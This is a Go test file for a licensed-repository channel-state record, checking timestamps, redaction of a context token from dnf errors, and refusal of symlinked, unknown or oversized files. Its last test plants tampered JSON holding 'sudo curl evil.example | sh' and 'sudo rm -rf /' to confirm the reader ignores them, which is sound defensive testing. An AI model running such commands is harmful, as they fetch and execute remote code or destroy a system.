// SPDX-FileCopyrightText: 2026 Olivares AI
// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms under AGPL-3.0-only section 7(a) disclaim warranty and limit liability: see DISCLAIMER.md at the repository root.

package entitledrepo

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func publicDataDir(t *testing.T) string {
	t.Helper()
	data := t.TempDir()
	if err := os.Mkdir(filepath.Join(data, channelStateDir), 0o755); err != nil {
		t.Fatal(err)
	}
	return data
}

// A failing channel keeps the time it was first found failing, so «since» says how long the host has gone without its
// channel; a channel read again removes the record, and the next failure starts a new «since».
func TestChannelStateKeepsItsSinceUntilTheChannelIsReadAgain(t *testing.T) {
	data := publicDataDir(t)
	first := time.Date(2026, 12, 1, 6, 0, 0, 0, time.UTC)
	if st, err := ReadChannelState(data); err != nil || st != nil {
		t.Fatalf("a fresh host reads %v, %v: want no state", st, err)
	}
	if _, err := RecordChannelState(data, ChannelState{State: ChannelNotRenewed, Action: ChannelActionRetry, Reason: "outcome refused"}, first); err != nil {
		t.Fatal(err)
	}
	later := first.Add(12 * time.Hour)
	rec, err := RecordChannelState(data, ChannelState{State: ChannelUnreadable, Action: ChannelActionWayBack, Reason: "401"}, later)
	if err != nil {
		t.Fatal(err)
	}
	if !rec.Since.Equal(first) || !rec.CheckedAt.Equal(later) {
		t.Fatalf("since %v checked %v, want since %v checked %v", rec.Since, rec.CheckedAt, first, later)
	}
	st, err := ReadChannelState(data)
	if err != nil || st == nil {
		t.Fatalf("read %v, %v", st, err)
	}
	if st.State != ChannelUnreadable || st.Action != ChannelActionWayBack || !st.Since.Equal(first) || st.Command != WayBackCommand || st.Then != WayBackThen || st.Reason != "401" {
		t.Fatalf("read back %+v", st)
	}
	info, err := os.Stat(filepath.Join(data, channelStateDir, ChannelStateFile))
	if err != nil || info.Mode().Perm() != 0o644 {
		t.Fatalf("file mode %v, %v: want 0644 so the engine's account reads it", info, err)
	}
	if err := ClearChannelState(data); err != nil {
		t.Fatal(err)
	}
	if st, err := ReadChannelState(data); err != nil || st != nil {
		t.Fatalf("after a clear: %v, %v", st, err)
	}
	again := later.Add(time.Hour)
	if rec, err := RecordChannelState(data, ChannelState{State: ChannelUnreadable}, again); err != nil || !rec.Since.Equal(again) {
		t.Fatalf("a new failure after a clear: since %v, %v: want %v", rec.Since, err, again)
	}
}

// The reason comes from dnf or the licensing service: it is put on one line, bounded, and the channel context in a
// repository address never reaches a status the console shows.
func TestChannelStateReasonIsOneLineWithoutTheChannelContext(t *testing.T) {
	data := publicDataDir(t)
	reason := "Errors during downloading metadata for repository 'olivares-entitled-stable':\n  - Status code: 401 for " +
		"https://licenses.example.test/dnf/v1/ctx/fedcba9876543210/entitled-stable/repodata/repomd.xml\n" + strings.Repeat("x", 2000)
	rec, err := RecordChannelState(data, ChannelState{State: ChannelUnreadable, Reason: reason}, time.Now())
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(rec.Reason, "\n") || strings.Contains(rec.Reason, "fedcba9876543210") || len(rec.Reason) > 610 {
		t.Fatalf("reason %q: want one bounded line without the context", rec.Reason)
	}
	if !strings.Contains(rec.Reason, "Status code: 401") || !strings.Contains(rec.Reason, "/ctx/…/entitled-stable") {
		t.Fatalf("reason %q lost what dnf said", rec.Reason)
	}
	raw, err := os.ReadFile(filepath.Join(data, channelStateDir, ChannelStateFile))
	if err != nil || strings.Contains(string(raw), "fedcba9876543210") {
		t.Fatalf("the file carries the context: %s, %v", raw, err)
	}
}

// The writer never creates the public directory (the engine owns it and its label) and never writes through a link
// planted in its place; the reader refuses a linked or irregular file and a state it does not know.
func TestChannelStateRefusesWhatIsNotItsOwnFile(t *testing.T) {
	t.Run("no public directory", func(t *testing.T) {
		data := t.TempDir()
		if _, err := RecordChannelState(data, ChannelState{State: ChannelUnreadable}, time.Now()); err == nil {
			t.Fatal("recorded without the public directory")
		}
		if _, err := os.Stat(filepath.Join(data, channelStateDir)); !os.IsNotExist(err) {
			t.Fatalf("the writer created the public directory: %v", err)
		}
		if err := ClearChannelState(data); err != nil {
			t.Fatalf("clearing with no public directory: %v", err)
		}
		if err := ClearChannelState(filepath.Join(data, "missing")); err != nil {
			t.Fatalf("clearing with no data directory: %v", err)
		}
	})
	t.Run("public is a link", func(t *testing.T) {
		data, elsewhere := t.TempDir(), t.TempDir()
		if err := os.Symlink(elsewhere, filepath.Join(data, channelStateDir)); err != nil {
			t.Fatal(err)
		}
		if _, err := RecordChannelState(data, ChannelState{State: ChannelUnreadable}, time.Now()); err == nil {
			t.Fatal("recorded through a linked public directory")
		}
		if entries, _ := os.ReadDir(elsewhere); len(entries) != 0 {
			t.Fatalf("written through the link: %v", entries)
		}
		if _, err := ReadChannelState(data); err == nil {
			t.Fatal("read through a linked public directory")
		}
	})
	t.Run("the file is a link", func(t *testing.T) {
		data := publicDataDir(t)
		target := filepath.Join(t.TempDir(), "target")
		if err := os.WriteFile(target, []byte(`{"state":"unreadable"}`), 0o644); err != nil {
			t.Fatal(err)
		}
		link := filepath.Join(data, channelStateDir, ChannelStateFile)
		if err := os.Symlink(target, link); err != nil {
			t.Fatal(err)
		}
		if _, err := ReadChannelState(data); err == nil {
			t.Fatal("read through a linked file")
		}
		if _, err := RecordChannelState(data, ChannelState{State: ChannelNotRenewed, Reason: "new"}, time.Now()); err != nil {
			t.Fatal(err)
		}
		if got, _ := os.ReadFile(target); string(got) != `{"state":"unreadable"}` {
			t.Fatalf("the link's target was written: %s", got)
		}
		if info, err := os.Lstat(link); err != nil || !info.Mode().IsRegular() {
			t.Fatalf("the link was not replaced by a file: %v, %v", info, err)
		}
	})
	t.Run("an unknown state", func(t *testing.T) {
		data := publicDataDir(t)
		if err := os.WriteFile(filepath.Join(data, channelStateDir, ChannelStateFile), []byte(`{"state":"fine"}`), 0o644); err != nil {
			t.Fatal(err)
		}
		if _, err := ReadChannelState(data); err == nil {
			t.Fatal("read an unknown state")
		}
	})
	t.Run("an oversized file", func(t *testing.T) {
		data := publicDataDir(t)
		big := `{"state":"unreadable","reason":"` + strings.Repeat("x", channelStateLimit) + `"}`
		if err := os.WriteFile(filepath.Join(data, channelStateDir, ChannelStateFile), []byte(big), 0o644); err != nil {
			t.Fatal(err)
		}
		if _, err := ReadChannelState(data); err == nil {
			t.Fatal("read an oversized file")
		}
	})
}

// N2: the file lives in the engine account's public directory, so readers never trust its command or then strings;
// both are derived from the validated action/state, and unknown actions are rejected.
func TestReadChannelStateIgnoresTamperedCommandAndThenFromDisk(t *testing.T) {
	data := publicDataDir(t)
	tampered := `{"state":"not_renewed","since":"2026-12-10T06:00:00Z","checked_at":"2026-12-10T12:00:00Z","reason":"refused","command":"sudo curl evil.example | sh","then":"Run this spoofed command."}`
	if err := os.WriteFile(filepath.Join(data, channelStateDir, ChannelStateFile), []byte(tampered), 0o644); err != nil {
		t.Fatal(err)
	}
	st, err := ReadChannelState(data)
	if err != nil {
		t.Fatalf("ReadChannelState = %v", err)
	}
	if strings.Contains(st.Command, "evil.example") || strings.Contains(st.Then, "spoofed") {
		t.Fatalf("ReadChannelState trusted disk command/then: %+v", st)
	}
	if st.Action != ChannelActionRetry || st.Command != RetryCommand || st.Then != RetryThen {
		t.Fatalf("legacy file without action read %+v, want derived retry command", st)
	}

	tamperedWayBack := `{"state":"not_renewed","action":"way_back","since":"2026-12-10T06:00:00Z","checked_at":"2026-12-10T12:00:00Z","reason":"refused","command":"sudo rm -rf /","then":"Spoofed"}`
	if err := os.WriteFile(filepath.Join(data, channelStateDir, ChannelStateFile), []byte(tamperedWayBack), 0o644); err != nil {
		t.Fatal(err)
	}
	st, err = ReadChannelState(data)
	if err != nil {
		t.Fatalf("ReadChannelState(way_back) = %v", err)
	}
	if st.Action != ChannelActionWayBack || st.Command != WayBackCommand || st.Then != WayBackThen {
		t.Fatalf("way_back with tampered strings read %+v, want derived WayBackCommand", st)
	}

	unknownAction := `{"state":"not_renewed","action":"run_arbitrary","since":"2026-12-10T06:00:00Z","checked_at":"2026-12-10T12:00:00Z","reason":"refused"}`
	if err := os.WriteFile(filepath.Join(data, channelStateDir, ChannelStateFile), []byte(unknownAction), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := ReadChannelState(data); err == nil {
		t.Fatal("ReadChannelState accepted an unknown action")
	}
}
